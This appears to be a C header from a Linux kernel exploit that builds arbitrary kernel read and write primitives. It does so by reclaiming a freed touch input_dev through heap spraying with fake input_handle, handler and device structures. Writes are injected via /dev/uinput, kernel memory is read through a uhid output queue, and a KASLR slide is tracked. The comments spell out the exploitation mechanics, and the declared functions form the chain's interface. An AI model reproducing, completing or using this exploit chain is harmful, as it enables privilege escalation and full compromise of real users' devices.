#ifndef KOZ_CHAIN_H
#define KOZ_CHAIN_H

#include "anchor.h"

/* Kernel write/read chain over the reclaimed touch input_dev.
 *
 * Two carriers drive the same anchor payload (fake input_handle H,
 * fake input_handler P, fake input_dev D and one pre-filled
 * input_value E):
 *
 *   pad    one fire = re-arm the payload, drain the previous spray,
 *          reclaim the freed 2k slot with a fresh grabbing fake dev and
 *          send the pad MUTE report.  The pre-filled record E is what
 *          reaches input_event_dispose(), so the write is 8 bytes.
 *
 *   uinput once D's owning uinput input_dev has ->grab = H, a plain
 *          write(2) to /dev/uinput injects the same record with no
 *          reclaim at all; EV_ABS adds a clean 4-byte store and EV_SYN
 *          an all-zero 8-byte one.
 *
 * All reads go through the anchor's outq: one 8-byte chain write points
 * outq[0] at the target, uhid_char_read() then copies it to a user page
 * that ends on a PROT_NONE guard, and the -EFAULT path skips the kfree.
 */
struct koz_chain {
    struct koz_anchor *anchor;
    int pad_fd;
    unsigned long long base;
    unsigned long long slide;

    int uin_fd;                    /* /dev/uinput carrier, -1 if absent */
    int uchain;                    /* carrier armed (dev->grab == H) */
    int sprayed;                   /* a spray is still queued on our cpu */
    unsigned nabs;                 /* usable EV_ABS axes on the carrier */
    unsigned abs_rot;
    unsigned abs_axis[KOZ_ABS_AXES];
    int abs_val[KOZ_ABS_AXES];     /* carrier absinfo[axis].value mirror */
};

int  koz_chain_setup(struct koz_chain *c, struct koz_anchor *a, int pad_fd,
                     unsigned long long base, unsigned long long slide);

/* Arm the anchor payload without firing it.  The bootstrap needs this
 * because its payload must be live before the touch sibling is freed. */
int  koz_chain_arm(struct koz_chain *c, unsigned long long target,
                   unsigned etype, unsigned ecode, int evalue);

/* One pad-carried write: arm + reclaim + report. */
int  koz_chain_pad_write(struct koz_chain *c, unsigned long long target,
                         unsigned etype, unsigned ecode, int evalue);

/* Carrier-dispatched writes.  EV_PWR = 8 bytes {0x16, code, value},
 * EV_SYN = 8 zero bytes, EV_ABS = 4 bytes (clean pointer halves). */
int  koz_chain_write(struct koz_chain *c, unsigned long long target,
                     unsigned etype, unsigned ecode, int evalue);
int  koz_chain_write_abs(struct koz_chain *c, unsigned long long target,
                         int value);

/* Read n bytes at target through the outq.  Returns 0 on success. */
int  koz_chain_read_n(struct koz_chain *c, unsigned long long target,
                      void *out, size_t n);
int  koz_chain_outq_read_n(struct koz_chain *c, void *out, size_t n);

int  koz_chain_selfcell(struct koz_chain *c, int first_armed);
int  koz_chain_uinput_arm(struct koz_chain *c);
int  koz_chain_quiesce(struct koz_chain *c);

#endif
